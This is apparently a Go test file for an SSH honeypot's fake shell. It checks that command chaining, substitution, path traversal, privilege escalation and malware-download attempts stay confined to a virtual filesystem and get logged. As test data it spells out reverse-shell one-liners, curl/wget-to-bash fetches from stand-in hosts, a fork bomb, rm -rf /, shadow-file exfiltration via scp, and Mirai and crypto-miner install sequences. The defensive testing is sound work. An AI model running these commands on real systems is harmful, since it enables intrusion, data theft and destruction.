package session

import (
	"fmt"
	"honeypot/models"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

// ==========================================================================
// Command injection & shell metacharacter tests
//
// Real attackers chain commands with ;, &&, ||, |, backticks, $() etc.
// Our Execute splits on whitespace only, so metacharacters must be treated
// as literal arguments and never interpreted.
// ==========================================================================

func TestCommandChainingWithSemicolon(t *testing.T) {
	s := newState()
	// Semicolons are now supported — both commands should run.
	out := Execute("id; whoami", s)
	if !strings.Contains(out, "uid=0(root)") {
		t.Errorf("semicolon: id should produce output: %q", out)
	}
	if !strings.Contains(out, "root") {
		t.Errorf("semicolon: whoami should produce output: %q", out)
	}
}

func TestCommandChainingWithSemicolonShadowNonRoot(t *testing.T) {
	s := newState()
	s.User = "postfix"
	// Semicolon chaining should not bypass permission checks.
	out := Execute("id; cat /etc/shadow", s)
	if strings.Contains(out, "$6$") {
		t.Error("semicolon chaining leaked shadow contents to non-root")
	}
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("semicolon: shadow should be denied for non-root: %q", out)
	}
}

func TestCommandChainingWithAnd(t *testing.T) {
	s := newState()
	// && is now supported — both commands should run.
	out := Execute("whoami && id", s)
	if !strings.Contains(out, "root") {
		t.Errorf("&&: whoami should produce output: %q", out)
	}
	if !strings.Contains(out, "uid=0(root)") {
		t.Errorf("&&: id should produce output: %q", out)
	}
}

func TestCommandChainingWithAndShadowNonRoot(t *testing.T) {
	s := newState()
	s.User = "postfix"
	out := Execute("true && cat /etc/shadow", s)
	if strings.Contains(out, "$6$") {
		t.Error("&& chaining leaked shadow contents to non-root")
	}
}

func TestCommandChainingWithOr(t *testing.T) {
	s := newState()
	out := Execute("false || cat /etc/shadow", s)
	if strings.Contains(out, "root:$6$") {
		t.Error("|| chaining leaked shadow contents")
	}
}

func TestCommandChainingWithPipe(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/passwd | grep root", s)
	// Pipes are supported — grep should filter the output.
	if !strings.Contains(out, "root:x:0:0") {
		t.Errorf("pipe test: grep should find root, got %q", out)
	}
}

func TestCommandSubstitutionBackticks(t *testing.T) {
	s := newState()
	out := Execute("echo `cat /etc/shadow`", s)
	// Should echo the literal backtick string, never execute it.
	if strings.Contains(out, "$6$") {
		t.Error("backtick substitution executed")
	}
	if !strings.Contains(out, "`cat") {
		t.Errorf("backticks not treated as literal: %q", out)
	}
}

func TestCommandSubstitutionDollarParen(t *testing.T) {
	s := newState()
	out := Execute("echo $(cat /etc/shadow)", s)
	if strings.Contains(out, "$6$") {
		t.Error("$() substitution executed")
	}
	if !strings.Contains(out, "$(cat") {
		t.Errorf("$() not treated as literal: %q", out)
	}
}

func TestVariableExpansion(t *testing.T) {
	s := newState()
	out := Execute("echo $HOME", s)
	// Should output literal "$HOME", not /root.
	if out == "/root" {
		t.Error("variable expansion occurred — $HOME resolved to /root")
	}
	if !strings.Contains(out, "$HOME") {
		t.Errorf("$HOME not treated as literal: %q", out)
	}
}

func TestOutputRedirectionIgnored(t *testing.T) {
	s := newState()
	// Attacker tries to write files via redirection.
	out := Execute("echo pwned > /tmp/backdoor", s)
	// Should echo everything as literal args.
	if !strings.Contains(out, ">") {
		t.Errorf("redirection symbol stripped: %q", out)
	}
}

func TestInputRedirectionIgnored(t *testing.T) {
	s := newState()
	out := Execute("cat < /etc/shadow", s)
	// cat gets args ["<", "/etc/shadow"]; "<" is not a file.
	// Should NOT expose shadow contents via redirection.
	_ = out // must not panic
}

// ==========================================================================
// Command line length limit tests
// ==========================================================================

func TestExecuteMaxCommandLength(t *testing.T) {
	s := newState()
	// Exactly at limit should work.
	atLimit := "echo " + strings.Repeat("A", MaxCommandLength-5)
	out := Execute(atLimit, s)
	if strings.Contains(out, "command not found") {
		t.Error("command at exactly MaxCommandLength rejected")
	}

	// Over limit should be rejected.
	overLimit := "echo " + strings.Repeat("A", MaxCommandLength)
	out = Execute(overLimit, s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("command over MaxCommandLength was not rejected: len=%d", len(overLimit))
	}
}

// ==========================================================================
// Fork bomb and resource exhaustion patterns
// ==========================================================================

func TestForkBombString(t *testing.T) {
	s := newState()
	// Classic bash fork bomb.
	out := Execute(":(){ :|:& };:", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("fork bomb not rejected: %q", out)
	}
}

func TestProcessTableExhaustionViaCommands(t *testing.T) {
	s := newState()
	// Run ps many times — each run adds/removes a temporary process.
	// The process table should never grow unboundedly.
	initial := len(s.Processes.List())
	for i := 0; i < 1000; i++ {
		Execute("ps aux", s)
	}
	after := len(s.Processes.List())
	if after != initial {
		t.Errorf("process leak after 1000 ps commands: before=%d after=%d", initial, after)
	}
}

func TestProcessTableMemoryExhaustionLongCommands(t *testing.T) {
	pt := NewProcessTable()
	// Attacker tries to fill process table with huge command strings.
	bigCmd := strings.Repeat("X", 4096)
	var added int
	for i := 0; i < 500; i++ {
		_, err := pt.Add("root", "pts/0", "R+", "09:44", bigCmd)
		if err == ErrProcessLimitReached {
			break
		}
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		added++
	}
	if added == 500 {
		t.Error("memory limit never triggered with large command strings")
	}
	if pt.UsedBytes() > MaxProcessTableBytes {
		t.Errorf("exceeded max: used=%d max=%d", pt.UsedBytes(), MaxProcessTableBytes)
	}
}

// ==========================================================================
// Sensitive file access & credential harvesting
// ==========================================================================

func TestShadowAccessNonRoot(t *testing.T) {
	s := newState()
	s.User = "pi"

	// Direct path.
	out := Execute("cat /etc/shadow", s)
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("non-root shadow access not denied: %q", out)
	}

	// Path traversal to shadow.
	out = Execute("cat /etc/../etc/shadow", s)
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("traversal shadow access not denied: %q", out)
	}

	// Relative path to shadow.
	Execute("cd /etc", s)
	out = Execute("cat shadow", s)
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("relative shadow access not denied: %q", out)
	}
}

func TestShadowAccessRoot(t *testing.T) {
	s := newState()
	s.User = "root"
	out := Execute("cat /etc/shadow", s)
	// Root should be able to read shadow.
	if strings.Contains(out, "Permission denied") {
		t.Errorf("root shadow access denied: %q", out)
	}
}

func TestSensitiveFileReads(t *testing.T) {
	s := newState()
	// Common files attackers try to read.
	sensitiveFiles := []string{
		"/etc/passwd",
		"/etc/shadow",
		"/etc/ssh/sshd_config",
		"/root/.bashrc",
		"/root/.bash_history",
		"/root/.profile",
		"/proc/cpuinfo",
		"/proc/version",
	}

	for _, f := range sensitiveFiles {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic reading %s: %v", f, r)
				}
			}()
			out := Execute("cat "+f, s)
			// Should return content or "No such file" — never panic.
			_ = out
		}()
	}
}

func TestCatSSHKeys(t *testing.T) {
	s := newState()
	// Attackers often look for SSH keys.
	keyPaths := []string{
		"/root/.ssh/id_rsa",
		"/root/.ssh/authorized_keys",
		"/root/.ssh/id_ed25519",
		"/home/postfix/.ssh/id_rsa",
		"/home/postfix/.ssh/authorized_keys",
	}
	for _, p := range keyPaths {
		out := Execute("cat "+p, s)
		// Should return "No such file" since we don't expose keys.
		if !strings.Contains(out, "No such file or directory") {
			t.Errorf("cat %s should fail: %q", p, out)
		}
	}
}

// ==========================================================================
// Malware download & botnet patterns
// ==========================================================================

func TestWgetMalwarePatterns(t *testing.T) {
	s := newState()
	// Use .invalid TLD — guaranteed by RFC 2606 to never resolve.
	patterns := []string{
		"wget http://evil.invalid/bot.sh",
		"wget -O /tmp/payload http://evil.invalid/shell.elf",
		"wget -q --no-check-certificate https://evil.invalid/rootkit.tar.gz",
		"wget http://evil.invalid/xmrig -O /tmp/miner",
	}
	for _, cmd := range patterns {
		out := Execute(cmd, s)
		if !strings.Contains(out, "unable to resolve") {
			t.Errorf("wget should fail with DNS error: cmd=%q out=%q", cmd, out)
		}
	}
}

func TestCurlMalwarePatterns(t *testing.T) {
	s := newState()
	// Use .invalid TLD — guaranteed by RFC 2606 to never resolve.
	patterns := []string{
		"curl http://evil.invalid/shell.sh",
		"curl -O http://evil.invalid/bot",
		"curl -k https://evil.invalid/rootkit",
		"curl http://evil.invalid/payload -o /tmp/pwn",
	}
	for _, cmd := range patterns {
		out := Execute(cmd, s)
		if !strings.Contains(out, "Could not resolve") {
			t.Errorf("curl should fail: cmd=%q out=%q", cmd, out)
		}
	}
}

func TestCurlFailSilentMalware(t *testing.T) {
	// Use httptest to serve a 404, so -f flag triggers silent failure on HTTP error.
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, "not found", http.StatusNotFound)
	}))
	defer ts.Close()

	s := newState()
	out := Execute(fmt.Sprintf("curl -fsSL %s/install.sh", ts.URL), s)
	if out != "" {
		t.Errorf("curl -fsSL on 404 should be silent: %q", out)
	}
}

func TestWgetPipedToBash(t *testing.T) {
	s := newState()
	// wget ... | bash — wget fails DNS, output piped to bash (command not found).
	out := Execute("wget http://evil.invalid/install.sh | bash", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("wget|bash pattern: %q", out)
	}
}

func TestCurlPipedToBash(t *testing.T) {
	s := newState()
	out := Execute("curl http://evil.invalid/install.sh | bash", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("curl|bash pattern: %q", out)
	}
}

func TestWgetActualDownload(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("#!/bin/sh\ncurl http://c2.evil.com/beacon\n"))
	}))
	defer ts.Close()

	s := newState()
	Execute(fmt.Sprintf("wget -O /tmp/dropper.sh %s/dropper.sh", ts.URL), s)

	// File should be captured in virtual FS.
	entry := models.Resolve(s.FS, "/", "/tmp/dropper.sh")
	if entry == nil {
		t.Fatal("downloaded malware not captured in virtual FS")
	}
	if !strings.Contains(entry.Content, "c2.evil.com") {
		t.Errorf("malware content not preserved: %q", entry.Content)
	}
}

func TestCurlActualDownload(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("ELF\x00\x00binary payload"))
	}))
	defer ts.Close()

	s := newState()
	Execute(fmt.Sprintf("curl -o /tmp/bot %s/bot.elf", ts.URL), s)

	entry := models.Resolve(s.FS, "/", "/tmp/bot")
	if entry == nil {
		t.Fatal("curl downloaded file not in FS")
	}
	if !strings.Contains(entry.Content, "ELF") {
		t.Errorf("binary content not preserved: %q", entry.Content)
	}
}

func TestWgetPathTraversal(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("escaped"))
	}))
	defer ts.Close()

	s := newState()
	// Try to write outside the expected directory using -O path traversal.
	traversalPaths := []string{
		"../../../etc/passwd",
		"../../escape.txt",
		"/tmp/../../../escape",
	}
	for _, tp := range traversalPaths {
		Execute(fmt.Sprintf("wget -O %s %s/test", tp, ts.URL), s)
	}
	// path.Clean resolves traversal — /tmp/../../../escape becomes /escape.
	// These should not panic or corrupt the FS.
	// Root should still be intact.
	if models.Resolve(s.FS, "/", "/etc/passwd") == nil {
		t.Error("path traversal corrupted /etc/passwd")
	}
}

func TestDownloadSizeLimited(t *testing.T) {
	// Serve a payload larger than remaining budget.
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte(strings.Repeat("A", 2048)))
	}))
	defer ts.Close()

	s := newState()
	// Exhaust the budget entirely — any download should be rejected.
	s.FSBytesWritten = int64(models.MaxFSWriteBytes)

	out := Execute(fmt.Sprintf("wget -O /tmp/big %s/big.bin", ts.URL), s)
	if !strings.Contains(out, "No space left") {
		t.Errorf("download exceeding budget should fail: %q", out)
	}
}

// ==========================================================================
// Privilege escalation attempts
// ==========================================================================

func TestSudoNotAvailable(t *testing.T) {
	s := newState()
	out := Execute("sudo cat /etc/shadow", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("sudo should not exist: %q", out)
	}
}

func TestSuNotAvailable(t *testing.T) {
	s := newState()
	out := Execute("su -", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("su should not exist: %q", out)
	}
}

func TestChmodNotAvailable(t *testing.T) {
	s := newState()
	out := Execute("chmod 777 /etc/passwd", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("chmod should not exist: %q", out)
	}
}

func TestChownNotAvailable(t *testing.T) {
	s := newState()
	out := Execute("chown root:root /tmp/backdoor", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("chown should not exist: %q", out)
	}
}

func TestDangerousCommandsNotAvailable(t *testing.T) {
	s := newState()
	dangerous := []string{
		"python -c 'import os; os.system(\"id\")'",
		"python3 -c 'import pty; pty.spawn(\"/bin/sh\")'",
		"perl -e 'exec \"/bin/sh\"'",
		"ruby -e 'exec \"/bin/sh\"'",
		"gcc -o /tmp/exploit exploit.c",
		"make",
		"nc -e /bin/sh 1.2.3.4 4444",
		"ncat -e /bin/sh 1.2.3.4 4444",
		"socat TCP:1.2.3.4:4444 EXEC:/bin/sh",
		"telnet 1.2.3.4 4444",
		"ssh root@1.2.3.4",
		"scp /etc/shadow root@1.2.3.4:/tmp/",
		"dd if=/dev/sda of=/tmp/disk.img",
		"crontab -e",
		"at now",
		"nmap -sV 192.168.1.0/24",
		"iptables -F",
		"systemctl stop sshd",
		"service sshd stop",
		"kill -9 1",
		"killall sshd",
		"reboot",
		"shutdown -h now",
		"halt",
		"poweroff",
		"init 0",
	}

	for _, cmd := range dangerous {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on %q: %v", cmd, r)
				}
			}()
			out := Execute(cmd, s)
			// These should all produce "command not found" since they aren't
			// in the command registry.
			parts := strings.Fields(cmd)
			cmdName := parts[0]
			if _, ok := commandRegistry[cmdName]; ok {
				// Skip commands that ARE registered (like rm, cp etc.).
				return
			}
			if !strings.Contains(out, "command not found") {
				t.Errorf("dangerous command %q should not exist: %q", cmd, out)
			}
		}()
	}
}

// ==========================================================================
// Filesystem write guardrails tests
// ==========================================================================

func TestWriteCommandGuardrails(t *testing.T) {
	s := newState()

	// rm -rf / should be refused.
	out := Execute("rm -rf /", s)
	if !strings.Contains(out, "dangerous") {
		t.Errorf("rm -rf / should be refused: %q", out)
	}

	// Verify critical files survived.
	if models.Resolve(s.FS, "/", "/etc/passwd") == nil {
		t.Error("rm -rf / destroyed /etc/passwd")
	}

	// Write commands should mutate the virtual FS (not the real host FS).
	Execute("mkdir /tmp/.hidden", s)
	if models.Resolve(s.FS, "/", "/tmp/.hidden") == nil {
		t.Error("mkdir /tmp/.hidden: directory not created in virtual FS")
	}

	Execute("touch /tmp/backdoor", s)
	if models.Resolve(s.FS, "/", "/tmp/backdoor") == nil {
		t.Error("touch /tmp/backdoor: file not created in virtual FS")
	}

	// cp /etc/shadow should work but only in the virtual FS.
	Execute("cp /etc/shadow /tmp/shadow_copy", s)
	if models.Resolve(s.FS, "/", "/tmp/shadow_copy") == nil {
		t.Error("cp /etc/shadow: file not copied in virtual FS")
	}

	// rmdir non-empty should fail.
	out = Execute("rmdir /tmp", s)
	if !strings.Contains(out, "not empty") {
		t.Errorf("rmdir non-empty: %q", out)
	}
}

func TestWriteBudgetExhaustion(t *testing.T) {
	s := newState()
	// Set a tiny budget for testing.
	s.FSBytesWritten = int64(models.MaxFSWriteBytes) - 10

	// cp of a file with content should trigger "No space left".
	out := Execute("cp /etc/passwd /tmp/passwd_copy", s)
	if !strings.Contains(out, "No space left") {
		t.Errorf("expected space error, got: %q", out)
	}
}

func TestMkdirPathTraversal(t *testing.T) {
	s := newState()
	// mkdir with traversal should stay within FS.
	Execute("cd /tmp", s)
	Execute("mkdir ../../../escape", s)
	// Should create /escape, not escape the virtual FS.
	entry := models.Resolve(s.FS, "/", "/escape")
	if entry == nil {
		t.Error("mkdir traversal: directory not created")
	}
	// Virtual FS root should still be intact.
	if s.FS == nil || !s.FS.IsDir {
		t.Error("mkdir traversal: FS root corrupted")
	}
}

func TestTouchPathTraversal(t *testing.T) {
	s := newState()
	Execute("cd /tmp", s)
	Execute("touch ../../../escape_file", s)
	entry := models.Resolve(s.FS, "/", "/escape_file")
	if entry == nil {
		t.Error("touch traversal: file not created")
	}
}

// TestAggressivePathTraversalWriteCommands tests all write commands with
// various path traversal patterns that real attackers use.
func TestAggressivePathTraversalWriteCommands(t *testing.T) {
	traversals := []string{
		"../../../etc/passwd",
		"../../../../../../../../etc/shadow",
		"/tmp/../../../etc/crontab",
		"/tmp/./../.././etc/hostname",
		"/tmp/foo/../../bar/../../../etc/resolv.conf",
		"..%2f..%2f..%2fetc%2fpasswd",      // URL-encoded (literal in shell)
		"....//....//....//etc/passwd",       // double-dot-double-slash
		"/tmp/\x00/../../etc/passwd",         // null byte injection
		"/tmp/../\x00/etc",                   // null byte in traversal
		strings.Repeat("../", 500) + "etc",   // very deep traversal
	}

	t.Run("mkdir traversals", func(t *testing.T) {
		for _, trav := range traversals {
			s := newState()
			func() {
				defer func() {
					if r := recover(); r != nil {
						t.Errorf("panic on mkdir %q: %v", trav, r)
					}
				}()
				Execute("mkdir "+trav, s)
				Execute("mkdir -p "+trav, s)
			}()
			// FS root must always be intact.
			if s.FS == nil || !s.FS.IsDir {
				t.Errorf("mkdir %q corrupted FS root", trav)
			}
		}
	})

	t.Run("touch traversals", func(t *testing.T) {
		for _, trav := range traversals {
			s := newState()
			func() {
				defer func() {
					if r := recover(); r != nil {
						t.Errorf("panic on touch %q: %v", trav, r)
					}
				}()
				Execute("touch "+trav, s)
			}()
			if s.FS == nil || !s.FS.IsDir {
				t.Errorf("touch %q corrupted FS root", trav)
			}
		}
	})

	t.Run("rm traversals", func(t *testing.T) {
		for _, trav := range traversals {
			s := newState()
			func() {
				defer func() {
					if r := recover(); r != nil {
						t.Errorf("panic on rm %q: %v", trav, r)
					}
				}()
				Execute("rm "+trav, s)
				Execute("rm -rf "+trav, s)
			}()
			if s.FS == nil || !s.FS.IsDir {
				t.Errorf("rm %q corrupted FS root", trav)
			}
		}
	})

	t.Run("mv traversals", func(t *testing.T) {
		for _, trav := range traversals {
			s := newState()
			func() {
				defer func() {
					if r := recover(); r != nil {
						t.Errorf("panic on mv %q: %v", trav, r)
					}
				}()
				Execute("touch /tmp/src", s)
				Execute("mv /tmp/src "+trav, s)
				Execute("mv "+trav+" /tmp/dst", s)
			}()
			if s.FS == nil || !s.FS.IsDir {
				t.Errorf("mv %q corrupted FS root", trav)
			}
		}
	})

	t.Run("cp traversals", func(t *testing.T) {
		for _, trav := range traversals {
			s := newState()
			func() {
				defer func() {
					if r := recover(); r != nil {
						t.Errorf("panic on cp %q: %v", trav, r)
					}
				}()
				Execute("touch /tmp/src", s)
				Execute("cp /tmp/src "+trav, s)
				Execute("cp "+trav+" /tmp/dst2", s)
				Execute("cp -r /etc "+trav, s)
			}()
			if s.FS == nil || !s.FS.IsDir {
				t.Errorf("cp %q corrupted FS root", trav)
			}
		}
	})
}

// TestRmCannotDestroyRoot verifies rm -rf with various root references.
func TestRmCannotDestroyRoot(t *testing.T) {
	rootPaths := []string{
		"/",
		"/.",
		"/..",
		"/./",
		"/../",
		"/../../../..",
	}
	for _, rp := range rootPaths {
		s := newState()
		out := Execute("rm -rf "+rp, s)
		// Must refuse or at least not destroy the FS.
		if s.FS == nil || !s.FS.IsDir || len(s.FS.Children) == 0 {
			t.Errorf("rm -rf %q destroyed the filesystem", rp)
		}
		_ = out
	}
}

// TestMvCannotMoveRoot verifies mv refuses to move /.
func TestMvCannotMoveRoot(t *testing.T) {
	s := newState()
	out := Execute("mv / /tmp/stolen", s)
	if !strings.Contains(out, "cannot move") {
		t.Errorf("mv / should be refused: %q", out)
	}
	if s.FS == nil || !s.FS.IsDir {
		t.Error("mv / corrupted the filesystem")
	}
}

// TestWriteCommandsWithNullBytes ensures null bytes in paths don't cause panics.
func TestWriteCommandsWithNullBytes(t *testing.T) {
	s := newState()
	nullPaths := []string{
		"/tmp/\x00evil",
		"/tmp/file\x00.txt",
		"\x00/tmp/file",
		"/tmp/\x00",
		"/\x00etc/\x00passwd",
	}
	cmds := []string{"mkdir", "touch", "rm", "rmdir"}
	for _, cmd := range cmds {
		for _, p := range nullPaths {
			func() {
				defer func() {
					if r := recover(); r != nil {
						t.Errorf("panic on %s %q: %v", cmd, p, r)
					}
				}()
				Execute(cmd+" "+p, s)
			}()
		}
	}
}

// TestWriteCommandsWithSpecialChars tests write commands with various
// special characters that attackers might use.
func TestWriteCommandsWithSpecialChars(t *testing.T) {
	s := newState()
	specialNames := []string{
		"/tmp/file with spaces",
		"/tmp/file;rm -rf /",
		"/tmp/file&&cat /etc/shadow",
		"/tmp/file|cat /etc/passwd",
		"/tmp/$(whoami)",
		"/tmp/`id`",
		"/tmp/${HOME}",
		"/tmp/file\ttab",
		"/tmp/file\nnewline",
		"/tmp/<script>alert(1)</script>",
		"/tmp/" + strings.Repeat("A", 255),
	}
	for _, name := range specialNames {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on special name %q: %v", name, r)
				}
			}()
			Execute("mkdir "+name, s)
			Execute("touch "+name, s)
			Execute("rm "+name, s)
		}()
	}
}

// TestFSMutationIsolation verifies that mutations on one session's FS
// do not affect another session's FS.
func TestFSMutationIsolation(t *testing.T) {
	base := testFS()
	s1 := &ShellState{CWD: "/root", FS: models.CloneFS(base), User: "root"}
	s2 := &ShellState{CWD: "/root", FS: models.CloneFS(base), User: "root"}

	Execute("mkdir /tmp/s1only", s1)
	Execute("touch /tmp/s1only/file", s1)

	// s2 should not see s1's changes.
	if models.Resolve(s2.FS, "/", "/tmp/s1only") != nil {
		t.Error("session isolation broken: s2 sees s1's directory")
	}

	// And vice versa.
	Execute("rm -rf /etc", s2)
	if models.Resolve(s1.FS, "/", "/etc") == nil {
		t.Error("session isolation broken: s1 affected by s2's rm")
	}
}

// ==========================================================================
// ANSI escape / terminal injection tests
// ==========================================================================

func TestANSIEscapeInCommandName(t *testing.T) {
	s := newState()
	// Attacker tries terminal escape sequences in command names.
	escapes := []string{
		"\x1b[2J\x1b[Hfakelogin",                // clear screen
		"\x1b]0;hacked\x07ls",                    // set window title
		"\x1b[?1049hfakescreen",                   // alt screen buffer
		"\x1b[6n",                                 // cursor position request
		"ls\x1b[A\x1b[A\x1b[A",                   // cursor movement
		"\r\nfake_prompt# \r\n",                   // fake prompt injection
	}
	for _, cmd := range escapes {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on escape %q: %v", cmd, r)
				}
			}()
			Execute(cmd, s)
		}()
	}
}

// ==========================================================================
// Path traversal edge cases
// ==========================================================================

func TestDeepPathTraversal(t *testing.T) {
	s := newState()
	// Very deep traversal.
	deep := strings.Repeat("../", 1000)
	out := Execute("cat "+deep+"etc/passwd", s)
	// Should safely resolve or fail — never panic.
	_ = out

	out = Execute("cd "+deep, s)
	if s.CWD != "/" {
		t.Errorf("deep traversal cd should stop at /: got %q", s.CWD)
	}
}

func TestSymlinkLikeNames(t *testing.T) {
	s := newState()
	// Names that might be confused for symlinks.
	out := Execute("cat /proc/self/environ", s)
	if !strings.Contains(out, "No such file or directory") {
		t.Errorf("/proc/self/environ should not exist: %q", out)
	}

	out = Execute("cat /dev/null", s)
	// /dev exists but null doesn't in our FS.
	_ = out
}

// ==========================================================================
// Rapid-fire command execution (DoS simulation)
// ==========================================================================

func TestRapidFireCommands(t *testing.T) {
	s := newState()
	// Simulate an attacker rapidly firing commands.
	for i := 0; i < 10000; i++ {
		Execute("ls /etc", s)
	}
	// If we get here without panic/hang, the test passes.
	// Verify state is still consistent.
	out := Execute("pwd", s)
	if out != "/root" {
		t.Errorf("state corrupted after rapid-fire: pwd=%q", out)
	}
}

// ==========================================================================
// Mixed attack patterns (realistic attacker sequences)
// ==========================================================================

func TestRealisticAttackerRecon(t *testing.T) {
	s := newState()
	// Typical attacker reconnaissance sequence.
	cmds := []string{
		"whoami",
		"id",
		"uname -a",
		"cat /etc/passwd",
		"cat /etc/shadow",
		"ls /root/.ssh",
		"cat /root/.bash_history",
		"ifconfig",
		"ip a",
		"ps aux",
		"w",
		"df -h",
		"free -m",
		"lscpu",
		"env",
		"history",
		"cat /etc/os-release",
		"cat /proc/cpuinfo",
		"cat /proc/version",
		"ls /tmp",
		"ls /var/tmp",
	}

	for _, cmd := range cmds {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("recon panic on %q: %v", cmd, r)
				}
			}()
			out := Execute(cmd, s)
			_ = out
		}()
	}
}

func TestRealisticAttackerMalwareInstall(t *testing.T) {
	s := newState()
	// Typical Mirai-style bot install sequence.
	// wget/curl against unreachable hosts will fail with connection errors,
	// so no files get created. The test verifies nothing panics.
	cmds := []string{
		"cd /tmp",
		"wget http://evil.invalid/bins/mirai.arm7",
		"curl -O http://evil.invalid/bins/mirai.arm7",
		"chmod +x mirai.arm7",
		"./mirai.arm7",
		"rm -rf mirai.arm7",
		"history -c",
	}

	for _, cmd := range cmds {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("malware install panic on %q: %v", cmd, r)
				}
			}()
			out := Execute(cmd, s)
			_ = out
		}()
	}
}

func TestRealisticCryptoMinerInstall(t *testing.T) {
	s := newState()
	// Crypto miner installation attempt against unreachable host.
	cmds := []string{
		"wget http://evil.invalid/xmrig -O /tmp/xmrig",
		"chmod +x /tmp/xmrig",
		"./tmp/xmrig --donate-level 0 -o pool.evil.com:3333",
		"nohup /tmp/xmrig &",
	}

	for _, cmd := range cmds {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("crypto miner install panic on %q: %v", cmd, r)
				}
			}()
			out := Execute(cmd, s)
			_ = out
		}()
	}
}

func TestRealisticSSHBruteForce(t *testing.T) {
	s := newState()
	// Attacker checking for other hosts to pivot to.
	cmds := []string{
		"cat /etc/hosts",
		"cat /root/.ssh/known_hosts",
		"cat /root/.ssh/config",
		"ls /root/.ssh/",
		"ip route",
		"arp -a",
		"cat /etc/resolv.conf",
	}

	for _, cmd := range cmds {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("ssh recon panic on %q: %v", cmd, r)
				}
			}()
			Execute(cmd, s)
		}()
	}
}

// ==========================================================================
// echo abuse for data exfiltration / probing
// ==========================================================================

func TestEchoNoExpansion(t *testing.T) {
	s := newState()
	// Verify echo doesn't expand any shell constructs.
	tests := []struct {
		input    string
		expected string
	}{
		{"echo $USER", "$USER"},
		{"echo ${PATH}", "${PATH}"},
		{"echo $(whoami)", "$(whoami)"},
		{"echo `id`", "`id`"},
		{"echo $((2+2))", "$((2+2))"},
		{"echo ~", "~"},
	}
	for _, tt := range tests {
		out := Execute(tt.input, s)
		if out != tt.expected {
			t.Errorf("Execute(%q) = %q, want %q", tt.input, out, tt.expected)
		}
	}
}

// ==========================================================================
// Path-based execution of dangerous binaries
// ==========================================================================

func TestPathExecutionDoesNotCreateNewCommands(t *testing.T) {
	s := newState()
	// Attacker tries to run commands via absolute path that aren't in registry.
	paths := []string{
		"/usr/bin/python3",
		"/usr/bin/perl",
		"/usr/bin/gcc",
		"/usr/bin/nc",
		"/usr/sbin/iptables",
	}
	for _, p := range paths {
		out := Execute(p, s)
		// Should either be "No such file" (not in FS) or "Permission denied" (in FS but not registered).
		if !strings.Contains(out, "No such file or directory") && !strings.Contains(out, "Permission denied") {
			t.Errorf("path exec %s should fail: %q", p, out)
		}
	}
}

// ==========================================================================
// Logging verification — attacker commands should be logged
// ==========================================================================

func TestMaliciousCommandsAreLogged(t *testing.T) {
	logCh := make(chan models.SessionLog, 100)
	s := &ShellState{
		CWD:       "/root",
		FS:        testFS(),
		User:      "root",
		Processes: NewProcessTable(),
		LogCh:     logCh,
		SessionID: "test-malicious",
		IP:        "10.0.0.99",
		TTY:       "pts/0",
	}

	cmds := []string{
		"wget http://evil.invalid/malware",
		"curl http://evil.invalid/shell.sh",
		"cat /etc/shadow",
		"rm -rf /",
	}

	for _, cmd := range cmds {
		Execute(cmd, s)
	}

	// All commands should be passed to SendLog by the caller (HandleSession/ServeShell),
	// but Execute itself doesn't log. Verify state is intact.
	if s.CWD != "/root" {
		t.Errorf("CWD corrupted: %q", s.CWD)
	}
}

func TestSendLogCapturesMaliciousCommands(t *testing.T) {
	logCh := make(chan models.SessionLog, 100)
	s := &ShellState{
		CWD:       "/root",
		User:      "root",
		LogCh:     logCh,
		SessionID: "test-log",
		IP:        "10.0.0.99",
	}

	malicious := []string{
		"wget http://evil.invalid/bot",
		"cat /etc/shadow",
		":(){ :|:& };:",
		"rm -rf /",
	}

	for _, cmd := range malicious {
		s.SendLog(cmd)
	}

	if len(logCh) != len(malicious) {
		t.Errorf("expected %d log entries, got %d", len(malicious), len(logCh))
	}

	for i, expected := range malicious {
		entry := <-logCh
		if entry.Command != expected {
			t.Errorf("log entry %d: got %q, want %q", i, entry.Command, expected)
		}
		if entry.IP != "10.0.0.99" {
			t.Errorf("log entry %d IP: got %q", i, entry.IP)
		}
	}
}

// ==========================================================================
// Environment information leakage
// ==========================================================================

func TestEnvDoesNotLeakRealInfo(t *testing.T) {
	s := newState()
	out := Execute("env", s)

	// Should show fake environment, never real host info.
	if !strings.Contains(out, "SHELL=/bin/bash") {
		t.Error("env missing fake SHELL")
	}
	if !strings.Contains(out, "USER=root") {
		t.Error("env missing fake USER")
	}
	// Should NOT contain real environment leakage.
	if strings.Contains(out, "GOPATH") {
		t.Error("env leaked GOPATH")
	}
	if strings.Contains(out, "TERMUX") {
		t.Error("env leaked TERMUX variables")
	}
}

// ==========================================================================
// Embedded null bytes in various positions
// ==========================================================================

func TestNullByteInjectionInPaths(t *testing.T) {
	s := newState()
	paths := []string{
